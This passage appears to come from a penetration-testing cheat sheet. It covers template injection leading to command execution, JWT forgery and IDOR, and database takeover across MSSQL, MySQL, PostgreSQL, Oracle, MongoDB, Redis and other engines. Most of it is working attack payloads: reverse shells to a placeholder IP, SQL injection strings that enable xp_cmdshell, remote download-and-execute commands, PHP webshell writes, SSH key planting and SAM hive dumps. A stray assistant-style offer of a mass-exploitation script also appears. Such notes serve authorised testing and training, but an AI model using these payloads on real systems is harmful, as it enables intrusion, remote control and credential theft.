| Let's see | Meaning | After that |
|---|---|---|
| `Content-Type: application/json` | Standard JSON response | JSON/NoSQL injection testing |
| `Content-Type: text/html` from an API | ⚠️ Template engine behind the scenes | **serious SSTI candidate** |
| Incomplete HTML or fragment | Server-side rendering | `{{7*7}}` and `${7*7}` test |
| Python traceback error | debug enabled | Reading source and variables |

> **Rule:** If an API returns rendered HTML instead of JSON, that means a Template Engine (Jinja2, Mako, Thymeleaf, ERB) is active in the response path. This is the only signal sufficient to initiate the SSTI test.

## 11.25 SSTI in Action - Detect Engine and Find Vulnerable Field

```bash
# 1. Place diagnostic payloads in various registration/profile fields
#    Jinja2 / Twig
-d '{"username":"u1","firstName":"{{7*7}}"}'
#    Mako / Velocity
-d '{"firstName":"${7*7}"}'
#    ERB / Ruby
-d '{"firstName":"<%= 7*7 %>"}'
#    Ruby interpolation
-d '{"firstName":"#{7*7}"}'

# 2. Login and read the same field from an endpoint that renders it
curl -s http://$IP/api/v1/profile -H "Authorization: Bearer $TOKEN" | grep -E 'firstName|name'
```

| Result | Interpretation | Action |
|---|---|---|
| `49` is back | The engine is the same family | Go to RCE verification |
| `${7*7}` just returned | The engine is not Mako or the field is not rendering | Try another field |
| `7777777` | Jinja2 with strings | Definitive verification of Jinja2 |
| `{{7*7}}` exactly | The field is escaped | Find another render path |

**KEY NOTE:** The payload must be in the same field that the server **renders** — not just any field. In many apps, only `username` or `display name` is used in the page format. Try the fields one by one and log in with your account each time and see the output.

```text
# Engine map → Payload
Jinja2 (Python)   {{7*7}}        → {{7*'7'}} = 7777777
Mako (Python)     ${7*7}         → ${7*7} = 49
Twig (PHP)        {{7*7}} → {{7*'7'}} Error
Smarty (PHP)      {7*7}          → {7*7} = 49
Thymeleaf (Java)  ${7*7}         → *{7*7}
Freemarker (Java) ${7*7}         → <#assign ex="freemarker...">
Velocity (Java)   #set($x=7*7)$x
ERB (Ruby)        <%= 7*7 %>     → 49
Ruby inline       #{7*7}         → 49
Handlebars (Node) {{7*7}} → Error in normal mode
```

## 11.26 SSTI → RCE → Shell

```bash
# Verify command execution (Mako — Python)
${self.module.cache.util.os.popen('id').read()}
${__import__('os').popen('id').read()}

# Jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# Twig (PHP)
{{["id"]|filter("system")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

```bash
# Reverse shell from within SSTI — base64 the payload so that special characters are not broken
CMD='bash -i >& /dev/tcp/'"$LHOST"'/443 0>&1'
B64=$(printf '%s' "$CMD" | base64 -w0)
# Then in the format:
# Mako:  ${__import__('os').popen('echo BASE64|base64 -d|bash').read()}
# Jinja2:{{ cycler.__init__.__globals__.os.popen('echo BASE64|base64 -d|bash').read() }}

# Listener
nc -lvnp 443
```

| Tip | The reason |
|---|---|
| Base64 the payload | `&`, `>`, `"` are broken in JSON/HTML |
| Use `bash` not `sh` | `dash` does not support `/dev/tcp` |
| Put `&` at the end of the payload URL | Otherwise, curl hangs until the end of the response |
| After shell, upgrade TTY | `python3 -c 'import pty;pty.spawn("/bin/bash")'` |

## 11.27 API Token Abuse — From Token to Admin

```bash
# 1. Identify the token type (decode the payload)
echo -n "$TOKEN" | cut -d'.' -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | jq
# ↳ {"sub":"65","type":"refresh"} or {"typ":"pat"} or {"type":"access"}

# 2. Test the token on identity endpoints
for ep in /api/v1/user /api/v1/auth/me /api/v1/auth/myself /api/v1/profile; do
  echo "=== $ep ==="
  curl -s "http://$IP$ep" -H "Authorization: Bearer $TOKEN" -w '\n[HTTP %{http_code}]\n'
done

# 3. IDOR / BOLA — change object identifier
curl -s "http://$IP/api/v1/chats/6/messages" -H "Authorization: Bearer $TOKEN"   # your own
curl -s "http://$IP/api/v1/chats/7/messages" -H "Authorization: Bearer $TOKEN"   # someone else's
curl -s "http://$IP/api/v1/users/1" -H "Authorization: Bearer $TOKEN"            # Admin?

# 4. Refresh → Access (when you only have refresh)
curl -s -X POST "http://$IP/api/v1/auth/refresh" \
  -H 'Content-Type: application/json' -d "{\"refresh_token\":\"$REFRESH\"}"
curl -s -X POST "http://$IP/api/v1/auth/refresh" -H "Authorization: Bearer $REFRESH"
```

```python
# 5. JWT forgery when SECRET_KEY is exposed
import jwt, datetime
payload = {
    "sub": "1",                      # Admin ID
    "type": "access",
    "iat": int(datetime.datetime.now().timestamp()),
    "exp": int((datetime.datetime.now() + datetime.timedelta(days=1)).timestamp()),
}
forged = jwt.encode(payload, "$JWT_SECRET", algorithm="HS256")
print(forged)
```

```bash
# 6. Using a fake token on the admin path
curl -s http://$IP/api/v1/admin/users -H "Authorization: Bearer $FORGED" -w '\n[%{http_code}]\n'
```

| Found | Meaning | After that |
|---|---|---|
| `type:"refresh"` | Long term token | Convert to access |
| `type:"pat"` | Personal Access Token | Testing on Git/CI APIs |
| `sub` can be changed | Vertical IDOR | Admin path test |
| `SECRET_KEY` in env/JS | Complete forgery | JWT forge |

## 11.28 Complete chain: SPA → API → SSTI → RCE

```text
[1] home page curl → List the JS files
      ↓
[2] grep on JS → /api/v1, auth/register, auth/refresh
      ↓
[3] /openapi.json test → Complete list of endpoints
      ↓
[4] Registration + login → access_token and refresh_token
      ↓
[5] Checking Content-Type → HTML from API = SSTI candidate
      ↓
[6] Injection in profile fields → {{7*7}} / ${7*7} / <%= 7*7 %>
      ↓
[7] Confirmation of RCE → os.popen('id')
      ↓
[8] Reverse shell (base64) → Stable Shel
      ↓
[9] PrivEsc (Chapter 6) → root
```


# 12. Databases — Enumeration, Exploit and RCE

## 12.1 MSSQL

```sql
';EXEC xp_cmdshell 'powershell -c "$client = New-Object System.Net.Sockets.TCPClient(''10.10.10.10'',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + ''PS '' + (pwd).Path + ''> '';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"';--
```



```sql
';EXEC xp_cmdshell 'nc.exe 10.10.10.10 4444 -e cmd.exe';--
```
## 12.2 MySQL

```sql
';DROP TABLE IF EXISTS commandexec;CREATE TABLE commandexec(data text);SELECT sys_exec('/bin/bash -c "/usr/bin/nc 10.10.10.10 4444 -e /bin/bash"') INTO OUTFILE '/tmp/test';--
```

### 12.2.1 UDF

```sql
';CREATE FUNCTION sys_exec RETURNS int SONAME 'lib_mysqludf_sys.so';SELECT sys_exec('nc 10.10.10.10 4444 -e /bin/bash');--
```


## 12.3 PostgreSQL

```sql
';DROP TABLE IF EXISTS commandexec;CREATE TABLE commandexec(data text);COPY commandexec FROM PROGRAM '/usr/bin/nc.traditional -e /bin/bash 10.10.10.10 4444';--
```


## 12.4 Oracle

```sql
';BEGIN EXECUTE IMMEDIATE 'CREATE OR REPLACE AND RESOLVE JAVA SOURCE NAMED "HostUtil" AS import java.io.*; public class HostUtil { public static String run(String command) { try { BufferedReader myReader = new BufferedReader(new InputStreamReader(Runtime.getRuntime().exec(command).getInputStream())); String stemp, str = ""; while ((stemp = myReader.readLine()) != null) str += stemp + "\n"; myReader.close(); return str; } catch (Exception e) { return e.toString(); } } }'; END;--
```

next ==>

```sql
';SELECT HostUtil.run('/bin/bash -c "/usr/bin/nc 10.10.10.10 4444 -e /bin/bash"') FROM dual;--
```

## 12.5 SQLITE

```sql
';ATTACH DATABASE '/var/www/test.db' AS test;CREATE TABLE test.commandexec(data text);INSERT INTO test.commandexec(data) VALUES (readfile('/etc/passwd'));--
```

## 12.6 IBM DB2

```sql
';CREATE PROCEDURE exec_cmd(IN cmd varchar(255)) EXTERNAL NAME 'libc!system' LANGUAGE C PARAMETER STYLE DB2SQL; CALL exec_cmd('nc 10.10.10.10 4444 -e /bin/bash');--
```




### 12.6.1 PostgreSQL (your case)


```sql
';DROP TABLE IF EXISTS shell;CREATE TABLE shell(output text);COPY shell FROM PROGRAM 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 4444 >/tmp/f';--
```

#### 12.6.1.1 MySQL with UDF


```sql
';CREATE FUNCTION sys_exec RETURNS integer SONAME 'lib_mysqludf_sys.so';SELECT sys_exec('bash -c "bash -i >& /dev/tcp/10.10.10.10/4444 0>&1"');--
```

#### 12.6.1.2 MSSQL with PowerShell


```sql
';EXEC xp_cmdshell 'powershell -c "$client = New-Object System.Net.Sockets.TCPClient(''10.10.10.10'',4444);$stream = $client.GetStream();$writer = new-object System.IO.StreamWriter($stream);$writer.WriteLine(''PS '' + (pwd).Path + ''> '');$writer.Flush();while(($bytes = New-Object byte[] 1024) -and ($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String ) + ''PS '' + (pwd).Path + ''> '';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"';--
```

#### 12.6.1.3 Oracle with Java

```sql
';SELECT DBMS_JAVA.RUNJAVA('oracle/aurora/util/Wrapper cp /bin/bash -c /usr/bin/nc 10.10.10.10 4444 -e /bin/bash') FROM dual;--
```



#### 12.6.1.4 Linux (with bash)

```bash
bash -c 'bash -i >& /dev/tcp/10.10.10.10/4444 0>&1'
```

#### 12.6.1.5 Windows (with PowerShell)

powershell

```powershell
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```



### 12.6.2 Definitely before the performance

1. Start the Netcat listener:

bash

nc -lvnp 4444

2. Replace your IP address
3. Check the file path (eg `/usr/bin/nc` or `/bin/nc`)

```bash
mysql -u root -p'pass' -h X.X.X.X -P xxx --skip-ssl-verify-server-cert
```

select version();
select system_user();
show databases;
SELECT user, authentication_string FROM mysql.user WHERE user = 'corp';
      (  column,       column     )   (databse or table)     (  condition   )

MSSQL:
```bash
impacket-mssqlclient username:password@IP -windows-auth
```

---

| Db                       | **common suffix**                              | **Binary or text signature (cat or file output)**                                                  | **Kali tool for reading and clean extraction of information**           |
| ------------------------ | -------------------------------------------- | --------------------------------------------------------------------------------------------- | ----------------------------------------------------------- |
| **SQLite**               | `.db`, `.sqlite`, `.sqlite3`                 | The word `SQLite format 3` can be seen at the beginning of the file.                                            | `sqlite3 <file>`<br><br>  <br><br>`strings <file>`          |
| **MySQL / MariaDB**      | `.sql` (backup) <br><br> <br><br> or data folder | The backup file is completely text and the word `MySQL dump` is clear in it.                                | `cat <file> \| grep -i "INSERT INTO"`                       |
| **PostgreSQL**           | `.sql` or `.dump`                            | Text or binary files with `PGDMP` at the beginning of the file.                                      | `pg_restore` or simple text editors                         |
| **MongoDB** (NoSQL)      | `.bson`                                      | Binary structure, but keywords and values appear in plain text with strange characters.   | `bsondump <file>`                                           |
| **Redis** (In-Memory)    | `.rdb`                                       | At the beginning of the file, the word `REDIS` and its version (such as `0009`) can be seen.                               | `rdb --command json <file>`                                 |
| **Microsoft SQL Server** | `.mdf`, `.bak`                               | Very heavy binary file. For backups, the term `TAPE` or Microsoft database headers can be seen. | Migration to a live MSSQL or advanced database reconstruction tools |


## 12.7 MSSQL (continued)
```sql
impacket-mssqlclient / SQLCMD
```
```sql
impacket-mssqlclient Administrator:Lab123@10.10.10.10 -windows-auth
```

### 12.7.1 auth
```sql
SELECT SYSTEM_USER;
```
```sql
SELECT IS_SRVROLEMEMBER('sysadmin');
```
  ===> 1

#### 12.7.1.1 Advanced Options
```sql
EXECUTE sp_configure 'show advanced options', 1;
```
```sql
RECONFIGURE;
```

##### 12.7.1.1.1 xp_cmdshell
```sql
EXECUTE sp_configure 'xp_cmdshell', 1;
```
```sql
RECONFIGURE;
```

```sql
EXEC xp_cmdshell 'whoami';
```

###### 12.7.1.1.1.1 reverse shell
```sql
EXEC xp_cmdshell 'powershell -c "IEX(New-Object Net.WebClient).DownloadString(''http://ATTACKER/shell.ps1'')"';
```

## 12.8 MySQL (continued)
mysql CLI
```sql
mysql -u root -p'Lab123' -h 10.10.10.10
```

### 12.8.1 auth (continued)
```sql
SELECT user();
```
```sql
SHOW GRANTS;
```
 ===>  FILE  SUPER

#### 12.8.1.1 RCE
##### 12.8.1.1.1 A: FILE privilege → Webshell
```sql
SELECT "<?php system($_GET['cmd']); ?>"
```
```sql
INTO OUTFILE "/var/www/html/shell.php";
```

##### 12.8.1.1.2 B:UDF (User Defined Function) → OS CMD
```sql
CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_mysqludf_sys.so';
```

```sql
SELECT sys_exec('id');
```


## 12.9 PostgreSQL (continued)
psql
```sql
psql -h 10.10.10.10 -U postgres -W
```

### 12.9.1 auth (continued)
```sql
SELECT current_user;
```
```sql
SELECT usesuper FROM pg_user WHERE usename=current_user;
```
  ===>  usesuper = true
#### 12.9.1.1 RCE (continued)
A: COPY FROM PROGRAM:
```sql
COPY cmd_exec FROM PROGRAM 'id';
```
or
```sql
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"';
```

*****
B: Large Object + C:
*****

## 12.10 Oracle (continued)
sqlplus
sqlplus system/Lab123@10.10.10.10/XE
```sql
sqlplus user/pass@TARGET
```

### 12.10.1 auth (continued)
```sql
SELECT * FROM user_role_privs;
```
  ===>   DBA

#### 12.10.1.1 RCE (continued)
```sql
CREATE OR REPLACE AND RESOLVE JAVA SOURCE NAMED "CmdExec" AS
import java.io.*;
public class CmdExec {
  public static void run(String cmd) throws IOException {
    Runtime.getRuntime().exec(cmd);
  }
};
```

```sql
BEGIN
CmdExec.run('id');
END;
/
```
	bash -c "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1"

*****
UTL_FILE
DBMS_SCHEDULER
*****

## 12.11 MongoDB
```sql
mongo mongodb://TARGET
```

### 12.11.1 auth (continued)
```sql
db.runCommand({connectionStatus:1})
```

#### 12.11.1.1 RCE (continued)
```sql
db.eval("require('child_process').exec('id')")
```


nable OS Command Execution — Cheat Sheet**

| **Database** | **Command/Procedure** | **Privileges Needed** | **Description** |
|---|---|---|---|
| **MSSQL** (Windows) | `EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;` | `sysadmin` or `ALTER SETTINGS` | Enable OS shell via `xp_cmdshell` |
| **MSSQL** (full chain) | `EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;` | `sysadmin` | Full enable sequence |
| **MSSQL** (run cmd) | `EXEC xp_cmdshell 'whoami';` | — | Execute OS command |
| **MySQL / MariaDB** | `SELECT LOAD_FILE('/etc/passwd');` | `FILE` privilege | Read server files |
| **MySQL / MariaDB** | `SELECT "<?php system($_GET['c']); ?>" INTO OUTFILE '/var/www/shell.php';` | `FILE` + write perms | Write web shell |
| **MySQL / MariaDB** | `SET GLOBAL general_log_file = '/var/www/shell.php'; SET GLOBAL general_log = ON; SELECT '<?php system($_GET[\'c\']); ?>';` | `SUPER` + `FILE` | Log-based shell write |
| **Oracle** | `CREATE OR REPLACE LIBRARY ...;` + `CREATE FUNCTION ...;` | `CREATE LIBRARY` + `CREATE PROCEDURE` | Java/C-based OS command (complex) |
| **Oracle** | `EXEC DBMS_JAVA.GRANT_PERMISSION(...);` + Java stored procedure | `JAVAUSERPRIV` + `JAVASYSPRIV` | Java-based OS command |
| **PostgreSQL** | `CREATE EXTENSION plpython3u; CREATE FUNCTION ...;` | `SUPERUSER` | Python-based OS command |
| **PostgreSQL** | `COPY (SELECT 'test') TO PROGRAM 'whoami';` | `SUPERUSER` | Execute via COPY (9.3+) |
| **PostgreSQL** | `CREATE EXTENSION plsh;` (if available) | `SUPERUSER` | Shell via PL/sh |
| **SQLite** | `ATTACH DATABASE '/var/www/shell.php' AS shell; CREATE TABLE shell.data (data TEXT); INSERT INTO shell.data VALUES ('<?php system($_GET["c"]); ?>');` | Write permission to filesystem | Write file via ATTACH |
| **DB2** | `CALL SYSPROC.ADMIN_CMD('export to /tmp/output.csv ...');` | `DBADM` or `SYSADM` | File write via admin cmd |
| **SAP HANA** | `CREATE OR REPLACE PROCEDURE ... LANGUAGE PYTHON ...` | `EXTENDED PROCEDURE` + `PYTHON` | Python-based command exec |

---



#### 12.11.1.2 🔹 MSSQL (SQL Server)
```sql
-- Step-by-step enable
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- Execute
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -enc <base64_revshell>';
EXEC xp_cmdshell 'certutil -urlcache -f http://<attacker>/shell.exe C:\temp\shell.exe && C:\temp\shell.exe';
```

**Check privs:**
```sql
SELECT IS_SRVROLEMEMBER('sysadmin');
SELECT * FROM fn_my_permissions(NULL, 'SERVER') WHERE permission_name = 'ALTER SETTINGS';
```

---

#### 12.11.1.3 🔹 MySQL / MariaDB
```sql
-- Check privileges
SHOW GRANTS;
SELECT user, file_priv, super_priv FROM mysql.user WHERE user = USER();

-- Read file
SELECT LOAD_FILE('/etc/passwd');
SELECT LOAD_FILE('C:\\Windows\\System32\\drivers\\etc\\hosts');

-- Write webshell (requires INTO OUTFILE)
SELECT '<?php system($_GET["c"]); ?>'
INTO OUTFILE '/var/www/html/shell.php'
FIELDS TERMINATED BY ''
LINES TERMINATED BY '';

-- Log-based write (when OUTFILE blocked but SUPER+FILE)
SET GLOBAL general_log_file = '/var/www/html/shell.php';
SET GLOBAL general_log = ON;
SELECT '<?php system($_REQUEST["c"]); ?>';
SET GLOBAL general_log = OFF;

-- UDF-based command exec (advanced)
-- lib_mysqludf_sys.so / lib_mysqludf_sys.dll
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys.so';
SELECT sys_exec('id');
```

---

#### 12.11.1.4 🔹 PostgreSQL
```sql
-- Check superuser
SELECT current_setting('is_superuser');
SELECT usesuper FROM pg_user WHERE usename = current_user;

-- Method 1: COPY TO PROGRAM (easiest)
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec (output text);
COPY cmd_exec FROM PROGRAM 'id';
COPY cmd_exec FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.14.x/4444 0>&1"';
SELECT * FROM cmd_exec;

-- Method 2: Python extension (if plpython3u available)
CREATE EXTENSION IF NOT EXISTS plpython3u;
CREATE OR REPLACE FUNCTION py_cmd(cmd text)
  RETURNS text
  AS $$
    import subprocess
    return subprocess.check_output(cmd, shell=True).decode()
  $$ LANGUAGE plpython3u;
SELECT py_cmd('id');

-- Method 3: CGI / webshell (if web accessible)
COPY (SELECT $$<?php system($_GET['c']); ?>$$)
TO '/var/www/html/pgshell.php';
```

---

#### 12.11.1.5 🔹 Oracle Database
```sql
-- Check privileges
SELECT * FROM session_privs;
SELECT * FROM user_sys_privs WHERE privilege LIKE '%JAVA%' OR privilege LIKE '%LIBRARY%';

-- Method 1: Java stored procedure (requires JAVASYSPRIV)
BEGIN
  DBMS_JAVA.GRANT_PERMISSION(
    'SCOTT',
    'SYS:java.io.FilePermission',
    '/bin/bash',
    'execute'
  );
END;
/

CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSCommand" AS
import java.io.*;
public class OSCommand {
  public static String exec(String cmd) throws Exception {
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line, out = "";
    while ((line = br.readLine()) != null) out += line + "\n";
    return out;
  }
}
/

CREATE OR REPLACE FUNCTION os_exec(cmd VARCHAR2) RETURN VARCHAR2 AS
  LANGUAGE JAVA NAME 'OSCommand.exec(java.lang.String) return java.lang.String';
/

SELECT os_exec('whoami') FROM dual;
```

---

#### 12.11.1.6 🔹 SQLite
```sql
-- SQLite write webshell via ATTACH
ATTACH DATABASE '/var/www/html/shell.php' AS x;
CREATE TABLE x.t (data TEXT);
INSERT INTO x.t VALUES ('<?php system($_REQUEST["c"]); ?>');
DETACH DATABASE x;
```

---

#### 12.11.1.7 🔹 DB2 (IBM)
```sql
-- Requires DBADM or SYSADM
CALL SYSPROC.ADMIN_CMD('SELECT * FROM sysibm.sysdummy1');
CALL SYSPROC.ADMIN_CMD('EXPORT TO /tmp/data.csv OF DEL SELECT * FROM sysibm.sysdummy1');
```

---

#### 12.11.1.8 🔹 MongoDB (NoSQL — different paradigm)
```js
// Arbitrary JS eval (older versions)
db.eval("shell_exec('whoami')");

// MapReduce RCE (if configured with insecure mode)
db.runCommand({
  mapReduce: 'collection',
  map: function() { shell_exec('id'); },
  reduce: function(k,v) { return v; },
  out: { inline: 1 }
})
```
> MongoDB has no built-in OS command exec — relies on `--noscripting` disabled + `JavascriptEnabled: true`.

---

### 12.11.2 Quick Check: Am I Sysadmin/Admin?

| **DB** | **Command** |
|---|---|
| **MSSQL** | `SELECT IS_SRVROLEMEMBER('sysadmin');` |
| **MySQL** | `SELECT user, File_priv, Super_priv FROM mysql.user WHERE user = USER();` |
| **PostgreSQL** | `SELECT usesuper FROM pg_user WHERE usename = current_user;` |
| **Oracle** | `SELECT * FROM session_privs WHERE privilege LIKE '%DBA%';` |
| **SQLite** | No concept of admin — file permissions only |
| **DB2** | `SELECT * FROM sysibm.sysdbauth WHERE grantee = USER;` |

---

### 12.11.3 One-Liners for Fast Pentesting

**MSSQL (full enable + exec):**
```sql
EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami';
```

**MySQL (write shell via log):**
```sql
SET GLOBAL general_log_file='/var/www/s.php';SET GLOBAL general_log=ON;SELECT '<?php system($_GET["c"]);?>';
```

**PostgreSQL (COPY command exec):**
```sql
DROP TABLE IF EXISTS t;CREATE TABLE t(c text);COPY t FROM PROGRAM 'id';
```

Let me know if you want a **mass-enumeration script** (for when you have SQLi and need to fingerprint + exploit the backend DB automatically).



## 12.12 Comparison table of database management commands

| **operation**          | **MySQL / MariaDB**            | **PostgreSQL**                             | **MS SQL Server (MSSQL)**                      | **SQLite**                 |
| ---------------------- | ------------------------------ | ------------------------------------------ | ---------------------------------------------- | -------------------------- |
| **Login (CLI)**         | `mysql -u root -p`             | `psql -U postgres`                         | `sqlcmd -S localhost -U sa`                    | `sqlite3 database.db`      |
| **list of databases**    | `SHOW DATABASES;`              | `\l` or `SELECT datname FROM pg_database;` | `SELECT name FROM sys.databases;`              | (is a file)              |
| **choose database**     | `USE db_name;`                 | `\c db_name`                               | `USE db_name;`                                 | (selected during login) |
| **list of tables**         | `SHOW TABLES;`                 | `\dt`                                      | `SELECT name FROM sysobjects WHERE xtype='U';` | `.tables`                  |
| **See table structure** | `DESC table_name;`             | `\d table_name`                            | `sp_help table_name;`                          | `.schema table_name`       |
| **list of users**       | `SELECT user FROM mysql.user;` | `\du`                                      | `SELECT name FROM sys.sql_logins;`             | (does not have)                    |
| **database version**       | `SELECT @@version;`            | `SELECT version();`                        | `SELECT @@version;`                            | `SELECT sqlite_version();` |
| **limit output**   | `LIMIT 5`                      | `LIMIT 5`                                  | `SELECT TOP 5 ...`                             | `LIMIT 5`                  |

---

## 12.13 Common SQL commands (common to most systems)

These commands for data manipulation (DML) are almost the same in all of them:

- **Data search:**

```sql
SELECT column1, column2 FROM table_name WHERE condition ORDER BY column1 DESC;
```

- **Adding data (for creating backdoor in applications):**

```sql
INSERT INTO users (username, password) VALUES ('hacker', 'pass123');
```

- **Updating (for example, changing the admin password):**

```sql
UPDATE users SET password='new_password' WHERE username='admin';
```

- **Delete data:**

```sql
DELETE FROM logs WHERE id < 100;
```


---

## 12.14 Advanced and security commands (for Pentest)

When you access a database, these commands will help you understand how much access you have:

### 12.14.1 in MySQL (to read system files)


```SQL
SELECT LOAD_FILE('/etc/passwd');
SELECT 'shell code' INTO OUTFILE '/var/www/html/shell.php';
```

### 12.14.2 in MSSQL (to execute system commands)

If you have `sa` access, you can enable CMD:


```SQL
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

### 12.14.3 in PostgreSQL (to read the file)


```SQL
CREATE TABLE temp(t text);
COPY temp FROM '/etc/passwd';
SELECT * FROM temp;
```

---

```sql
SELECT LOAD_FILE('C:\\xampp\\mysql\\data\\test\\SAM') INTO OUTFILE 'C:\\xampp\\htdocs\\sam_dump.txt';
SELECT LOAD_FILE('C:\\xampp\\mysql\\data\\test\\SYSTEM') INTO OUTFILE 'C:\\xampp\\htdocs\\system_dump.txt';
```

```sql
C:\xampp\mysql\bin\mysql.exe -u root -e "SHOW DATABASES;"

C:\xampp\mysql\bin\mysql.exe -u root -e "USE creds; SHOW TABLES;"

C:\xampp\mysql\bin\mysql.exe -u root -e "USE creds; SELECT * FROM creds;"
```



## 12.15 NoSQL Injection — MongoDB

```bash
# Authentication Bypass in JSON
{"username":{"$ne":null},"password":{"$ne":null}}
{"username":"admin","password":{"$regex":"^a"}}

# In URL-encoded form
username[$ne]=x&password[$ne]=x
username=admin&password[$regex]=^pass

# Data extraction with $regex (Blind)
{"username":"admin","password":{"$regex":"^a"}}   # true/false based on answer

# tools
nosqlmap -u http://$IP/login --data 'user=*&pass=*'
```

```javascript
// $where and running JS (old versions / admin role)
{"$where":"this.username=='admin'"}
{"$where":"sleep(5000)"}
{"$where":"function(){return true}"}
```

## 12.16 Redis — RCE scenarios

```bash
redis-cli -h $IP
INFO
CONFIG GET dir
CONFIG GET dbfilename
DBSIZE ; KEYS *
GET <key>
# Writing Webshell
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET['c']); ?>"
SAVE
# Write SSH Key
CONFIG SET dir /root/.ssh
CONFIG SET dbfilename authorized_keys
SET x "\n\nssh-rsa AAAA... attacker@kali\n\n"
SAVE
# Module loading (Redis 5+)
MODULE LOAD /path/to/module.so
# or with tools
redis-rogue-server.py --rhost $IP --lhost $LHOST
```

| Version | Take it |
|---|---|
| No Auth | `CONFIG SET` + `SAVE` → Webshell/SSH |
| Auth with weak password | `hydra -P rockyou.txt redis://$IP` |
| Redis 4.x/5.x | `MODULE LOAD` / `SLAVEOF` + `redis-rogue-server` |
| TLS (6380) | `redis-cli --tls --insecure` |

## 12.17 Elasticsearch / Kibana

```bash
curl -s http://$IP:9200/_cat/indices?v
curl -s "http://$IP:9200/_search?q=password&pretty"
curl -s "http://$IP:9200/_nodes/settings?pretty" | grep -iE 'path|http'
# Writing files in older versions (CVE-2015-3337)
curl -XPUT 'http://$IP:9200/_snapshot/backup' -d '{"type":"fs","settings":{"location":"/var/www/html"}}'
# Kibana: CVE-2019-7609 (Timelion RCE) — /app/kibana#/dev_tools
```

## 12.18 Cassandra / CouchDB / InfluxDB

```bash
# Cassandra (9042) — no auth
cqlsh $IP 9042
cqlsh> DESCRIBE KEYSPACES; SELECT * FROM system_auth.roles;
# CouchDB (5984)
curl http://$IP:5984/_all_dbs
curl http://$IP:5984/_users/_all_docs
curl http://$IP:5984/_config
# InfluxDB (8086)
curl "http://$IP:8086/query?q=SHOW+DATABASES"
curl "http://$IP:8086/query?db=telegraf&q=SHOW+MEASUREMENTS"
```

## 12.19 Privesc through the database

```text
# MySQL
□ FILE privilege → LOAD_FILE + INTO OUTFILE (Webshell)
□ UDF (sys_exec/lib_mysqludf_sys) → RCE
□ MySQL 8: Check secure_file_priv
□ Creds in mysql.user (hash) → crack

# MSSQL
□ xp_cmdshell (requires sysadmin)
□ sp_OACreate / sp_OAMethod → WScript.Shell
□ xp_dirtree → SMB Hash Capture (Responder)
□ Impersonation: EXECUTE AS LOGIN = 'sa'
□ Linked Server → Move to another server
□ CLR Assembly → .NET implementation

# PostgreSQL
□ COPY ... FROM PROGRAM 'id'  (superuser)
□ lo_import/lo_export (file)
□ plpython3u / plperlu → RCE
□ pg_read_file / pg_ls_dir

# Oracle
□ odat all -s $IP -p 1521
□ DBMS_SCHEDULER / Java → RCE
□ SID Enumeration: odat sid-brute
```

```bash
# Transferring the database to the outside (only within the permitted test range)
mysqldump -h $IP -u root -p --all-databases > dump.sql
impacket-mssqlclient sa:'Pass'@$IP -windows-auth -command "BACKUP DATABASE master TO DISK='\\\\$LHOST\\share\\m.bak'"
psql "host=$IP user=postgres password=pass dbname=postgres" -c "COPY (SELECT 1) TO PROGRAM 'curl http://$LHOST/$(id -u)';"
```

## 12.20 Embedded databases and local files

```bash
# SQLite (.db/.sqlite files on the web)
sqlite3 db.sqlite '.tables' ; '.dump'
# Find the database file on the host
find / -name '*.db' -o -name '*.sqlite*' 2>/dev/null | head
# Credentials in config files
grep -rEi 'password|passwd|secret|api_key|token' /var/www /opt /home 2>/dev/null | head -50
```

**NOTE:** Before any write attempt (OUTFILE/COPY/WRITE), check the writable path and access of the web service; Writing to the wrong path leaves a clear fingerprint on the target host.

